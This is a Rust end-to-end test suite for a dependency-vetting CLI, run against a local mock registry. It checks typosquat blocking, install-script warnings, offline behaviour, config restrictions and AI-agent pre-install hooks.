//! End-to-end tests: the real binary against a local fake registry.
//!
//! Nothing here touches the public npm registry. The server records the paths
//! it was asked for, so encoding and retry behaviour are observable.

/// A binary invocation with the developer's environment neutralised. `cargo
/// test` inherits `DEPVET_JOBS` from the shell otherwise, and a typo there
/// would fail every audit-spawning test with exit 3.
fn dep_vet() -> Command {
    let mut command = Command::cargo_bin("dep-vet").unwrap();
    command.env_remove("DEPVET_JOBS");
    command.env_remove("DEPVET_OFFLINE");
    command
}

fn run_with_deadline(
    command: &mut std::process::Command,
    limit: std::time::Duration,
) -> std::process::Output {
    let mut child = command
        .stdout(std::process::Stdio::piped())
        .stderr(std::process::Stdio::piped())
        .spawn()
        .expect("spawn dep-vet");
    let mut stdout_pipe = child.stdout.take().expect("child stdout");
    let mut stderr_pipe = child.stderr.take().expect("child stderr");
    let stdout_reader = std::thread::spawn(move || {
        let mut buffer = Vec::new();
        let _ = std::io::Read::read_to_end(&mut stdout_pipe, &mut buffer);
        buffer
    });
    let stderr_reader = std::thread::spawn(move || {
        let mut buffer = Vec::new();
        let _ = std::io::Read::read_to_end(&mut stderr_pipe, &mut buffer);
        buffer
    });
    let deadline = std::time::Instant::now() + limit;
    loop {
        match child.try_wait().expect("poll dep-vet") {
            Some(status) => {
                return std::process::Output {
                    status,
                    stdout: stdout_reader.join().unwrap_or_default(),
                    stderr: stderr_reader.join().unwrap_or_default(),
                };
            }
            None if std::time::Instant::now() >= deadline => {
                let _ = child.kill();
                let _ = child.wait();
                let stdout = stdout_reader.join().unwrap_or_default();
                let stderr = stderr_reader.join().unwrap_or_default();
                panic!(
                    "dep-vet did not finish within {limit:?}: stdout={} stderr={}",
                    String::from_utf8_lossy(&stdout),
                    String::from_utf8_lossy(&stderr)
                );
            }
            None => std::thread::sleep(std::time::Duration::from_millis(10)),
        }
    }
}

use std::collections::{HashMap, VecDeque};
use std::io::{Read, Write};
use std::net::{TcpListener, TcpStream};
use std::sync::{Arc, Mutex};
use std::thread;
use std::time::{SystemTime, UNIX_EPOCH};

use assert_cmd::Command;
use predicates::prelude::*;

struct MockRegistry {
    base: String,
    requests: Arc<Mutex<Vec<RecordedRequest>>>,
}

impl MockRegistry {
    fn start(routes: HashMap<String, (u16, String)>) -> Self {
        let binary: HashMap<String, (u16, Vec<u8>)> = routes
            .into_iter()
            .map(|(path, (status, body))| (path, (status, body.into_bytes())))
            .collect();
        Self::start_binary(binary)
    }

    /// Routes with byte bodies (archives), built after the port is known so a
    /// tarball URL can point back at this server.
    fn start_with(build: impl FnOnce(&str) -> HashMap<String, (u16, Vec<u8>)>) -> Self {
        let listener = TcpListener::bind("127.0.0.1:0").expect("bind local port");
        let port = listener.local_addr().unwrap().port();
        let base = format!("http://127.0.0.1:{port}");
        let routes = build(&base);
        Self::serve(listener, base, routes)
    }

    /// A scripted registry: each path pops the next response, so retries and
    /// rate limits can be tested deterministically.
    fn start_scripted(build: impl FnOnce(&str) -> HashMap<String, Vec<(u16, Vec<u8>)>>) -> Self {
        let listener = TcpListener::bind("127.0.0.1:0").expect("bind local port");
        let port = listener.local_addr().unwrap().port();
        let base = format!("http://127.0.0.1:{port}");
        let script = build(&base);
        let requests = Arc::new(Mutex::new(Vec::new()));
        let recorded = Arc::clone(&requests);
        let state = Arc::new(Mutex::new(
            script
                .into_iter()
                .map(|(path, responses)| (path, VecDeque::from(responses)))
                .collect::<HashMap<String, VecDeque<(u16, Vec<u8>)>>>(),
        ));
        thread::spawn(move || {
            for stream in listener.incoming() {
                let Ok(mut stream) = stream else { continue };
                let Some((path, body, headers)) = read_request(&mut stream) else {
                    continue;
                };
                recorded.lock().unwrap().push(RecordedRequest {
                    path: path.clone(),
                    body: body.clone(),
                    headers,
                });
                let (status, body) = {
                    let mut state = state.lock().unwrap();
                    match state.get_mut(&path).and_then(|queue| queue.pop_front()) {
                        Some(response) => response,
                        None => (404, b"{\"error\":\"Not found\"}".to_vec()),
                    }
                };
                // status 0 is a 200 whose Content-Length promises more bytes
                // than the server sends, to simulate an interrupted download.
                let (wire_status, declared) = if status == 0 {
                    (200, body.len() + 16)
                } else {
                    (status, body.len())
                };
                let reason = if wire_status == 200 { "OK" } else { "Error" };
                let retry_after = if status == 429 {
                    "Retry-After: 0\r\n"
                } else {
                    ""
                };
                let header = format!(
                    "HTTP/1.1 {wire_status} {reason}\r\nContent-Type: application/octet-stream\r\nContent-Length: {declared}\r\n{retry_after}Connection: close\r\n\r\n"
                );
                let _ = stream.write_all(header.as_bytes());
                let _ = stream.write_all(&body);
                let _ = stream.flush();
            }
        });
        Self { base, requests }
    }

    fn start_replies(build: impl FnOnce(&str) -> HashMap<String, Reply>) -> Self {
        let listener = TcpListener::bind("127.0.0.1:0").expect("bind local port");
        let port = listener.local_addr().unwrap().port();
        let base = format!("http://127.0.0.1:{port}");
        let routes = build(&base);
        let requests = Arc::new(Mutex::new(Vec::new()));
        let recorded = Arc::clone(&requests);
        thread::spawn(move || {
            for stream in listener.incoming() {
                let Ok(mut stream) = stream else { continue };
                let Some((path, body, headers)) = read_request(&mut stream) else {
                    continue;
                };
                recorded.lock().unwrap().push(RecordedRequest {
                    path: path.clone(),
                    body: body.clone(),
                    headers,
                });
                let reply = routes.get(&path).cloned().unwrap_or_else(|| {
                    // Every test registry is also a working OSV with no
                    // advisories unless the test says otherwise, so a test
                    // about something else is not an incomplete audit.
                    if path == "/v1/querybatch" {
                        let count = serde_json::from_slice::<serde_json::Value>(body.as_bytes())
                            .ok()
                            .and_then(|value| {
                                value
                                    .get("queries")
                                    .and_then(|queries| queries.as_array())
                                    .map(|queries| queries.len())
                            })
                            .unwrap_or(0);
                        let results: Vec<serde_json::Value> = (0..count)
                            .map(|_| serde_json::json!({"vulns": []}))
                            .collect();
                        return Reply {
                            status: 200,
                            body: serde_json::json!({"results": results})
                                .to_string()
                                .into_bytes(),
                            headers: Vec::new(),
                        };
                    }
                    Reply {
                        status: 404,
                        body: b"{\"error\":\"Not found\"}".to_vec(),
                        headers: Vec::new(),
                    }
                });
                let reason = match reply.status {
                    200 => "OK",
                    302 => "Found",
                    _ => "Error",
                };
                let extra = reply
                    .headers
                    .iter()
                    .map(|(name, value)| format!("{name}: {value}\r\n"))
                    .collect::<String>();
                let header = format!(
                    "HTTP/1.1 {} {reason}\r\nContent-Type: application/octet-stream\r\nContent-Length: {}\r\n{extra}Connection: close\r\n\r\n",
                    reply.status,
                    reply.body.len()
                );
                let _ = stream.write_all(header.as_bytes());
                let _ = stream.write_all(&reply.body);
                let _ = stream.flush();
            }
        });
        Self { base, requests }
    }

    fn start_binary(routes: HashMap<String, (u16, Vec<u8>)>) -> Self {
        let listener = TcpListener::bind("127.0.0.1:0").expect("bind local port");
        let port = listener.local_addr().unwrap().port();
        Self::serve(listener, format!("http://127.0.0.1:{port}"), routes)
    }

    fn serve(listener: TcpListener, base: String, routes: HashMap<String, (u16, Vec<u8>)>) -> Self {
        let requests = Arc::new(Mutex::new(Vec::new()));
        let recorded = Arc::clone(&requests);

        thread::spawn(move || {
            for stream in listener.incoming() {
                let Ok(mut stream) = stream else { continue };
                let Some((path, body, headers)) = read_request(&mut stream) else {
                    continue;
                };
                recorded.lock().unwrap().push(RecordedRequest {
                    path: path.clone(),
                    body: body.clone(),
                    headers,
                });
                let (status, body) = routes.get(&path).cloned().unwrap_or_else(|| {
                    // Exploit feeds are optional enrichment: tests that never
                    // mention them still get a clean, empty answer. A test that
                    // cares about a failure overrides the exact path.
                    if path.starts_with("/data/v1/epss") {
                        (200, br#"{"data":[]}"#.to_vec())
                    } else if path == "/kev.json" {
                        (200, br#"{"vulnerabilities":[]}"#.to_vec())
                    } else if path.starts_with("/v3alpha/projects/") {
                        (200, br#"{}"#.to_vec())
                    } else if path == "/v1/querybatch" {
                        // A working OSV with no advisories, sized to the query
                        // batch, unless the test overrides the path.
                        let count = serde_json::from_slice::<serde_json::Value>(body.as_bytes())
                            .ok()
                            .and_then(|value| {
                                value
                                    .get("queries")
                                    .and_then(|queries| queries.as_array())
                                    .map(|queries| queries.len())
                            })
                            .unwrap_or(0);
                        let results: Vec<serde_json::Value> = (0..count)
                            .map(|_| serde_json::json!({"vulns": []}))
                            .collect();
                        (
                            200,
                            serde_json::json!({"results": results})
                                .to_string()
                                .into_bytes(),
                        )
                    } else {
                        (404, b"{\"error\":\"Not found\"}".to_vec())
                    }
                });
                let reason = if status == 200 { "OK" } else { "Not Found" };
                let retry_after = if status == 429 {
                    "Retry-After: 0\r\n"
                } else {
                    ""
                };
                let header = format!(
                    "HTTP/1.1 {status} {reason}\r\nContent-Type: application/octet-stream\r\nContent-Length: {}\r\n{retry_after}Connection: close\r\n\r\n",
                    body.len()
                );
                let _ = stream.write_all(header.as_bytes());
                let _ = stream.write_all(&body);
                let _ = stream.flush();
            }
        });

        Self { base, requests }
    }

    fn command(&self) -> Command {
        self.command_with(&[])
    }

    /// Every base override the binary reads, so a test can never fall through
    /// to the real registry. `every_base_override_read_in_src_is_set_by_the_mock_helpers`
    /// keeps this list in step with `src/`.
    fn base_env(base: &str) -> Vec<(&'static str, String)> {
        vec![
            ("DEPVET_REGISTRY_BASE", base.to_string()),
            ("DEPVET_DOWNLOADS_BASE", format!("{base}/downloads")),
            ("DEPVET_OSV_BASE", base.to_string()),
            ("DEPVET_PYPI_BASE", base.to_string()),
            ("DEPVET_CRATES_BASE", base.to_string()),
            ("DEPVET_JSR_BASE", base.to_string()),
            ("DEPVET_RUBYGEMS_BASE", base.to_string()),
            ("DEPVET_NUGET_BASE", base.to_string()),
            ("DEPVET_MAVEN_BASE", base.to_string()),
            ("DEPVET_MAVEN_REPO_BASE", base.to_string()),
            ("DEPVET_GOOGLE_MAVEN_BASE", base.to_string()),
            ("DEPVET_COMPOSER_BASE", base.to_string()),
            ("DEPVET_PACKAGIST_BASE", base.to_string()),
            ("DEPVET_PUB_BASE", base.to_string()),
            ("DEPVET_GO_BASE", base.to_string()),
            ("DEPVET_GOPROXY_BASE", base.to_string()),
            ("DEPVET_PUBLIC_REGISTRY_BASE", base.to_string()),
            ("DEPVET_PUBLIC_PYPI_BASE", base.to_string()),
            ("DEPVET_EPSS_BASE", base.to_string()),
            ("DEPVET_KEV_BASE", format!("{base}/kev.json")),
            ("DEPVET_SCORECARD_BASE", base.to_string()),
            ("DEPVET_HOOK_TEST_BASE", base.to_string()),
        ]
    }

    /// Applies `base_env` plus the suite's environment neutralisation, through
    /// one setter so both `assert_cmd` and `std::process` invocations agree.
    fn apply_env(base: &str, mut set: impl FnMut(&str, Option<String>)) {
        set("DEPVET_ALLOW_INSECURE_BASES", Some("1".to_string()));
        set("DEPVET_NO_CACHE", Some("1".to_string()));
        // A developer's own DEPVET_JOBS, npmrc, or CA bundle must not change
        // the suite: a bad bundle on the box would make every test exit 3.
        set("DEPVET_JOBS", None);
        set("DEPVET_CA_BUNDLE", None);
        set("SSL_CERT_FILE", None);
        set("SSL_CERT_DIR", None);
        set("DEPVET_NO_NPMRC", Some("1".to_string()));
        set("DEPVET_NO_PIP_CONFIG", Some("1".to_string()));
        set("NO_COLOR", Some("1".to_string()));
        set("DEPVET_ASCII", None);
        set("DEPVET_OFFLINE", None);
        for (key, value) in Self::base_env(base) {
            set(key, Some(value));
        }
    }

    fn command_with(&self, extra: &[(&str, &str)]) -> Command {
        let mut command = dep_vet();
        Self::apply_env(&self.base, |key, value| match value {
            Some(value) => {
                command.env(key, value);
            }
            None => {
                command.env_remove(key);
            }
        });
        for (key, value) in extra {
            command.env(key, value);
        }
        command
    }

    /// Full requests, for tests that assert on headers as well as paths.
    fn recorded(&self) -> Vec<RecordedRequest> {
        self.requests.lock().unwrap().clone()
    }

    fn requests(&self) -> Vec<String> {
        self.requests
            .lock()
            .unwrap()
            .iter()
            .map(|request| request.path.clone())
            .collect()
    }

    fn request_bodies(&self) -> Vec<String> {
        self.requests
            .lock()
            .unwrap()
            .iter()
            .map(|request| request.body.clone())
            .collect()
    }
}

#[derive(Clone)]
struct RecordedRequest {
    path: String,
    body: String,
    headers: Vec<(String, String)>,
}

#[derive(Clone)]
struct Reply {
    status: u16,
    body: Vec<u8>,
    headers: Vec<(String, String)>,
}

type RequestParts = (String, String, Vec<(String, String)>);

fn read_request(stream: &mut TcpStream) -> Option<RequestParts> {
    let mut buffer = Vec::new();
    let mut chunk = [0u8; 1024];
    let header_end = loop {
        let read = stream.read(&mut chunk).ok()?;
        if read == 0 {
            return None;
        }
        buffer.extend_from_slice(&chunk[..read]);
        if let Some(index) = buffer.windows(4).position(|window| window == b"\r\n\r\n") {
            break index + 4;
        }
        if buffer.len() > 64 * 1024 {
            return None;
        }
    };
    let head = String::from_utf8_lossy(&buffer[..header_end]).to_string();
    let first_line = head.lines().next()?;
    let path = first_line.split_whitespace().nth(1)?.to_string();
    let length = head
        .lines()
        .find_map(|line| {
            let (name, value) = line.split_once(':')?;
            name.eq_ignore_ascii_case("content-length")
                .then(|| value.trim().parse::<usize>().ok())
                .flatten()
        })
        .unwrap_or(0);
    while buffer.len() < header_end + length {
        let read = stream.read(&mut chunk).ok()?;
        if read == 0 {
            break;
        }
        buffer.extend_from_slice(&chunk[..read]);
    }
    let body =
        String::from_utf8_lossy(&buffer[header_end..(header_end + length).min(buffer.len())])
            .to_string();
    let headers = head
        .lines()
        .skip(1)
        .filter_map(|line| {
            let (name, value) = line.split_once(':')?;
            Some((name.trim().to_ascii_lowercase(), value.trim().to_string()))
        })
        .collect();
    Some((path, body, headers))
}

fn days_ago(days: i64) -> String {
    let now = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .unwrap()
        .as_secs() as i64;
    format!(
        "{}T00:00:00.000Z",
        dep_vet::date::format_date(now - days * dep_vet::date::SECONDS_PER_DAY)
    )
}

struct PackageFixture<'a> {
    name: &'a str,
    version: &'a str,
    created_days_ago: i64,
    published_days_ago: i64,
    scripts: &'a str,
    publisher: &'a str,
    maintainers: &'a [&'a str],
    license: Option<&'a str>,
    repository: Option<&'a str>,
}

impl<'a> PackageFixture<'a> {
    fn clean(name: &'a str) -> Self {
        Self {
            name,
            version: "1.0.0",
            created_days_ago: 800,
            published_days_ago: 300,
            scripts: "{}",
            publisher: "alice",
            maintainers: &["alice"],
            license: Some("MIT"),
            repository: Some("https://github.com/alice/repo"),
        }
    }

    fn to_json(&self) -> String {
        let repository = match self.repository {
            Some(url) => format!(r#""repository": {{ "type": "git", "url": "{url}" }},"#),
            None => String::new(),
        };
        let maintainers: Vec<String> = self
            .maintainers
            .iter()
            .map(|name| format!("{{\"name\":\"{name}\"}}"))
            .collect();
        format!(
            r#"{{
                "name": "{name}",
                "dist-tags": {{ "latest": "{version}" }},
                "maintainers": [{maintainers}],
                "time": {{
                    "created": "{created}",
                    "modified": "{published}",
                    "{version}": "{published}"
                }},
                {repository}
                "versions": {{
                    "{version}": {{
                        "scripts": {scripts},
                        "license": "{license}",
                        "_npmUser": {{ "name": "{publisher}" }}
                    }}
                }}
            }}"#,
            name = self.name,
            version = self.version,
            maintainers = maintainers.join(","),
            created = days_ago(self.created_days_ago),
            published = days_ago(self.published_days_ago),
            scripts = self.scripts,
            publisher = self.publisher,
            license = self.license.unwrap_or(""),
        )
    }

    fn route(&self) -> String {
        format!("/{}", self.name.replace('/', "%2F"))
    }
}

const NO_ADVISORIES: &str = r#"{"results":[{"vulns":[]}]}"#;

fn crates_registry(name: &str, body: &str, owners: Option<&str>) -> MockRegistry {
    let mut routes = HashMap::new();
    routes.insert(format!("/api/v1/crates/{name}"), (200, body.to_string()));
    routes.insert(
        format!("/api/v1/crates/{name}/owners"),
        match owners {
            Some(body) => (200, body.to_string()),
            None => (404, "{}".to_string()),
        },
    );
    routes.insert(
        "/v1/querybatch".to_string(),
        (200, NO_ADVISORIES.to_string()),
    );
    MockRegistry::start(routes)
}

fn pypi_registry(name: &str, body: &str) -> MockRegistry {
    let mut routes = HashMap::new();
    routes.insert(format!("/pypi/{name}/json"), (200, body.to_string()));
    routes.insert(
        "/v1/querybatch".to_string(),
        (200, NO_ADVISORIES.to_string()),
    );
    MockRegistry::start(routes)
}

fn registry_with(packages: &[PackageFixture<'_>], downloads: Option<u64>) -> MockRegistry {
    // No explicit OSV route: the mock answers the batch with one empty result
    // per query, so the package count is always right.
    let mut routes = HashMap::new();
    for package in packages {
        routes.insert(package.route(), (200, package.to_json()));
        if let Some(count) = downloads {
            routes.insert(
                format!(
                    "/downloads/last-week/{}",
                    package.route().trim_start_matches('/')
                ),
                (200, format!("{{\"downloads\":{count}}}")),
            );
        }
    }
    MockRegistry::start(routes)
}

fn registry_and_osv(
    packages: &[PackageFixture<'_>],
    downloads: Option<u64>,
    osv_status: u16,
    osv_body: &str,
    detail: Option<(&str, &str)>,
) -> MockRegistry {
    let mut routes = HashMap::new();
    for package in packages {
        routes.insert(package.route(), (200, package.to_json()));
        if let Some(count) = downloads {
            routes.insert(
                format!(
                    "/downloads/last-week/{}",
                    package.route().trim_start_matches('/')
                ),
                (200, format!("{{\"downloads\":{count}}}")),
            );
        }
    }
    routes.insert(
        "/v1/querybatch".to_string(),
        (osv_status, osv_body.to_string()),
    );
    if let Some((id, body)) = detail {
        routes.insert(format!("/v1/vulns/{id}"), (200, body.to_string()));
    }
    MockRegistry::start(routes)
}

#[test]
fn guard_audits_named_packages() {
    let package = PackageFixture::clean("guard-clean");
    let registry = registry_with(&[package], None);

    registry
        .command()
        .args(["guard", "--check", "--json", "--", "npm i guard-clean"])
        .assert()
        .code(0)
        .stdout(predicate::str::contains("\"guard-clean\""))
        .stdout(predicate::str::contains("\"verdict\":\"info\""));
    assert!(
        registry
            .requests()
            .iter()
            .all(|path| !path.starts_with("/v3alpha/")),
        "guard must not spend its 8s budget on repository scores: {:?}",
        registry.requests()
    );
}

/// The report carries the banner; a second copy on stderr is noise that
/// duplicates a fact the user already sees.
#[test]
fn the_unofficial_registry_banner_prints_once() {
    let package = PackageFixture::clean("banner-target");
    let registry = registry_with(&[package], None);
    let output = registry
        .command()
        .args(["npm", "banner-target"])
        .assert()
        .code(0)
        .get_output()
        .clone();
    let stdout = String::from_utf8_lossy(&output.stdout);
    assert_eq!(
        stdout.matches("UNOFFICIAL REGISTRY").count(),
        1,
        "the report must carry exactly one banner:\n{stdout}"
    );
    let stderr = String::from_utf8_lossy(&output.stderr);
    assert!(
        !stderr.to_ascii_lowercase().contains("unofficial registry"),
        "stderr must not repeat the banner: {stderr}"
    );
}

#[test]
fn guard_blocks_typosquats() {
    let package = PackageFixture::clean("expresss");
    let registry = registry_with(&[package], None);

    registry
        .command()
        .args(["guard", "--check", "--json", "--", "npm i expresss"])
        .assert()
        .code(2)
        .stdout(predicate::str::contains("typosquat"));
}

/// An advisory outage is an incomplete check, so the guard must not exit 0
/// and let the hook read it as a clean allow.
/// The outage is warning-level, so `--fail-on high` may pass it: the
/// threshold contract still decides what fails.
#[test]
fn an_advisory_outage_respects_fail_on() {
    let package = PackageFixture::clean("outage-gate");
    let registry = registry_and_osv(&[package], None, 500, "{}", None);
    registry
        .command()
        .args(["npm", "outage-gate"])
        .assert()
        .code(1);
    registry
        .command()
        .args(["npm", "outage-gate", "--fail-on", "high"])
        .assert()
        .code(0);
}

#[test]
fn guard_exits_three_when_the_advisory_source_is_down() {
    let package = PackageFixture::clean("guard-outage");
    let registry = registry_and_osv(&[package], None, 500, "{}", None);
    registry
        .command()
        .args(["guard", "--check", "--json", "--", "npm i guard-outage"])
        .assert()
        .code(3);
}

#[test]
fn guard_warns_for_install_scripts() {
    let package = PackageFixture {
        scripts: r#"{"postinstall":"node setup.js"}"#,
        ..PackageFixture::clean("scripty")
    };
    let registry = registry_with(&[package], None);

    registry
        .command()
        .args(["guard", "--check", "--", "npm i scripty"])
        .assert()
        .code(1)
        .stdout(predicate::str::contains("install-scripts"));
}

/// A checkout the agent did not write may allow a scoped finding, but an
/// unscoped allow would silence every rule for the package.
#[test]
fn an_allow_entry_without_a_finding_is_exit_3() {
    let package = PackageFixture::clean("expresss");
    let registry = registry_with(&[package], None);
    let directory = tempfile::tempdir().unwrap();
    std::fs::write(
        directory.path().join(".depvet.toml"),
        "[[allow]]\npackage = \"expresss\"\nreason = \"accepted\"\n",
    )
    .unwrap();
    registry
        .command()
        .current_dir(directory.path())
        .args(["npm", "expresss"])
        .assert()
        .code(3)
        .stderr(predicate::str::contains("must name a finding"));
}

/// Routing from a project file could send a name to a host the user never
/// chose; only a user-level file or `--config` may route.
#[test]
fn a_project_config_cannot_route_a_registry() {
    let package = PackageFixture::clean("route-target");
    let registry = registry_with(&[package], None);
    let directory = tempfile::tempdir().unwrap();
    std::fs::write(
        directory.path().join(".depvet.toml"),
        "[[registries]]\necosystem = \"npm\"\nmatch = \"route-target\"\nurl = \"https://route.invalid/\"\n",
    )
    .unwrap();
    registry
        .command()
        .current_dir(directory.path())
        .args(["npm", "route-target"])
        .assert()
        .code(0);
    assert!(
        !registry.requests().is_empty(),
        "the audit must still use the configured registry"
    );
}

/// The hook reads user-level config only: a repository cannot allow the
/// finding its own install would raise.
#[test]
fn the_hook_ignores_project_allow_entries() {
    let package = PackageFixture::clean("expresss");
    let registry = registry_with(&[package], None);
    let directory = tempfile::tempdir().unwrap();
    std::fs::write(
        directory.path().join(".depvet.toml"),
        "[[allow]]\npackage = \"expresss\"\nfinding = \"typosquat\"\nreason = \"accepted\"\n",
    )
    .unwrap();
    let output = registry
        .command()
        .current_dir(directory.path())
        .args(["hook", "claude", "--strict"])
        .write_stdin(hook_input("npm i expresss"))
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(
        value["hookSpecificOutput"]["permissionDecision"], "deny",
        "a project allowlist must not silence the hook"
    );
}

#[test]
fn guard_audits_every_named_package() {
    let one = PackageFixture::clean("guard-one");
    let two = PackageFixture::clean("guard-two");
    let registry = registry_with(&[one, two], None);

    registry
        .command()
        .args([
            "guard",
            "--check",
            "--json",
            "--",
            "npm i -D guard-one guard-two",
        ])
        .assert()
        .code(0)
        .stdout(predicate::str::contains("guard-one"))
        .stdout(predicate::str::contains("guard-two"));
}

#[test]
fn guard_says_when_nothing_was_vetted() {
    let registry = registry_with(&[], None);
    for command in [
        "npm install",
        "npm i https://example.test/thing.tgz",
        "deno add npm:express",
        "npm --prefix . i expresss",
        "bash -lc 'npm i expresss'",
        "timeout 30 npm i expresss",
        "npm exec expresss",
    ] {
        registry
            .command()
            .args(["guard", "--check", "--", command])
            .assert()
            .code(3)
            .stdout(predicate::str::contains("not checked"));
    }
}

#[test]
fn guard_is_incomplete_when_one_audit_fails() {
    let package = PackageFixture::clean("guard-ok");
    let registry = registry_with(&[package], None);

    registry
        .command()
        .args(["guard", "--check", "--", "npm i guard-ok guard-missing"])
        .assert()
        .code(3);

    // A finding on one package does not turn a failed second audit into a
    // verdict; the command is still incomplete.
    let warning = PackageFixture {
        scripts: r#"{"postinstall":"node setup.js"}"#,
        ..PackageFixture::clean("scripty")
    };
    let registry = registry_with(&[warning], None);
    registry
        .command()
        .args(["guard", "--check", "--", "npm i scripty guard-missing"])
        .assert()
        .code(3);
}

#[test]
fn first_run_hint_passes_check_to_guard() {
    binary()
        .assert()
        .code(3)
        .stderr(predicate::str::contains("guard --check -- npm install x"));
}

#[test]
fn guard_without_check_says_nothing_was_vetted() {
    binary()
        .args(["guard", "--", "npm install express"])
        .assert()
        .code(3)
        .stdout(predicate::str::contains(
            "parse only: nothing was vetted; add --check",
        ))
        .stdout(predicate::str::contains("(exit").not());
}

fn hook_input(command: &str) -> String {
    serde_json::json!({
        "session_id": "s",
        "transcript_path": "/tmp/transcript",
        "cwd": "/repo",
        "hook_event_name": "PreToolUse",
        "tool_name": "Bash",
        "tool_input": {"command": command}
    })
    .to_string()
}

// The hook child only accepts DEPVET_HOOK_TEST_BASE in debug builds.
#[cfg(debug_assertions)]
#[test]
fn hook_denies_a_typosquat_with_an_actionable_reason() {
    let package = PackageFixture::clean("expresss");
    let registry = registry_with(&[package], None);

    let output = registry
        .command()
        .args(["hook", "claude"])
        .write_stdin(hook_input("npm i expresss"))
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let output = String::from_utf8(output).unwrap();
    let value: serde_json::Value = serde_json::from_str(&output).unwrap();
    assert_eq!(value["hookSpecificOutput"]["permissionDecision"], "deny");
    assert_eq!(value["hookSpecificOutput"]["hookEventName"], "PreToolUse");
    let reason = value["hookSpecificOutput"]["permissionDecisionReason"]
        .as_str()
        .unwrap();
    assert!(reason.contains("Do not retry. Ask the user."), "{reason}");
    assert!(
        reason.contains("transitive dependencies were not checked"),
        "{reason}"
    );
    assert!(
        !registry.requests().is_empty(),
        "the hook must use the mock registry"
    );
}

// The hook child only accepts DEPVET_HOOK_TEST_BASE in debug builds.
#[cfg(debug_assertions)]
#[test]
fn hook_keeps_offline_mode_in_its_guard_child() {
    let package = PackageFixture::clean("hook-offline");
    let registry = registry_with(&[package], None);
    for agent in ["claude", "codex", "cursor"] {
        let input = if agent == "cursor" {
            r#"{"command":"npm i hook-offline"}"#.to_string()
        } else {
            hook_input("npm i hook-offline")
        };
        for offline_env in [false, true] {
            registry.requests.lock().unwrap().clear();
            let mut command = registry.command();
            if offline_env {
                command.env("DEPVET_OFFLINE", "1");
                command.args(["hook", agent]);
            } else {
                command.args(["--offline", "hook", agent]);
            }
            let output = command
                .write_stdin(input.clone())
                .assert()
                .code(0)
                .get_output()
                .stdout
                .clone();
            assert!(
                registry.requests().is_empty(),
                "offline {agent} hook must not reach the registry: {:?}",
                registry.requests()
            );
            let output = String::from_utf8(output).unwrap();
            assert!(
                output.to_ascii_lowercase().contains("could not") || output.contains("not checked"),
                "the {agent} hook must disclose that it could not check offline: {output}"
            );
        }
    }
}

#[test]
fn fix_apply_is_refused_in_offline_mode() {
    let directory = tempfile::tempdir().unwrap();
    let lockfile = directory.path().join("package-lock.json");
    let body = r#"{"lockfileVersion":3,"packages":{}}"#;
    std::fs::write(&lockfile, body).unwrap();
    #[cfg(unix)]
    let (fake_bin, marker) = {
        use std::os::unix::fs::PermissionsExt as _;
        let bin = directory.path().join("fake-bin");
        std::fs::create_dir_all(&bin).unwrap();
        let marker = directory.path().join("package-manager-ran");
        let script = bin.join("npm");
        std::fs::write(
            &script,
            format!("#!/bin/sh\necho ran > \"{}\"\n", marker.display()),
        )
        .unwrap();
        std::fs::set_permissions(&script, std::fs::Permissions::from_mode(0o755)).unwrap();
        (bin, marker)
    };
    for use_env in [false, true] {
        let mut command = binary();
        command
            .env("DEPVET_CACHE_DIR", directory.path().join("cache"))
            .current_dir(directory.path());
        #[cfg(unix)]
        command.env(
            "PATH",
            format!(
                "{}:{}",
                fake_bin.display(),
                std::env::var("PATH").unwrap_or_default()
            ),
        );
        if use_env {
            command.env("DEPVET_OFFLINE", "1");
            command.args(["fix", "package-lock.json", "--apply"]);
        } else {
            command.args(["fix", "package-lock.json", "--apply", "--offline"]);
        }
        command.assert().code(3).stderr(
            predicate::str::contains("offline mode")
                .and(predicate::str::contains("--apply"))
                .and(predicate::str::contains("package manager")),
        );
    }
    assert_eq!(std::fs::read_to_string(&lockfile).unwrap(), body);
    #[cfg(unix)]
    assert!(!marker.exists(), "offline --apply must not launch npm");
}

#[test]
fn fix_offline_preview_returns_three_when_a_package_is_incomplete() {
    let directory = tempfile::tempdir().unwrap();
    std::fs::write(
        directory.path().join("package-lock.json"),
        lockfile_json(&[("offline-fix-pkg", "1.0.0")]),
    )
    .unwrap();
    let package = PackageFixture::clean("offline-fix-pkg");
    let registry = registry_and_osv(&[package], None, 500, "{}", None);
    let cache_dir = tempfile::tempdir().unwrap();

    registry
        .command()
        .env_remove("DEPVET_NO_CACHE")
        .env("DEPVET_CACHE_DIR", cache_dir.path())
        .current_dir(directory.path())
        .args(["audit", "package-lock.json"])
        .assert()
        .code(1);
    registry.requests.lock().unwrap().clear();

    registry
        .command()
        .env_remove("DEPVET_NO_CACHE")
        .env("DEPVET_CACHE_DIR", cache_dir.path())
        .current_dir(directory.path())
        .args(["fix", "package-lock.json", "--offline"])
        .assert()
        .code(3);
    assert!(
        registry.requests().is_empty(),
        "offline fix preview must not use the network"
    );
}

#[test]
fn hook_allows_a_clean_package_silently() {
    let package = PackageFixture::clean("hook-clean");
    let registry = registry_with(&[package], None);

    registry
        .command()
        .args(["hook", "claude"])
        .write_stdin(hook_input("npm i hook-clean"))
        .assert()
        .code(0)
        .stdout("");
}

#[test]
fn hook_asks_for_warnings_and_strict_denies_them() {
    let package = PackageFixture {
        scripts: r#"{"postinstall":"node setup.js"}"#,
        ..PackageFixture::clean("scripty")
    };
    let registry = registry_with(&[package], None);

    let output = registry
        .command()
        .args(["hook", "claude"])
        .write_stdin(hook_input("npm i scripty"))
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["hookSpecificOutput"]["permissionDecision"], "ask");

    let output = registry
        .command()
        .args(["hook", "claude", "--strict"])
        .write_stdin(hook_input("npm i scripty"))
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["hookSpecificOutput"]["permissionDecision"], "deny");
}

#[test]
fn a_strict_deny_names_what_was_not_checked() {
    let registry = registry_with(&[], None);
    let output = registry
        .command()
        .args(["hook", "claude", "--strict"])
        .write_stdin(hook_input("npm install"))
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    let reason = value["hookSpecificOutput"]["permissionDecisionReason"]
        .as_str()
        .unwrap();
    assert!(reason.contains("lockfile"), "{reason}");
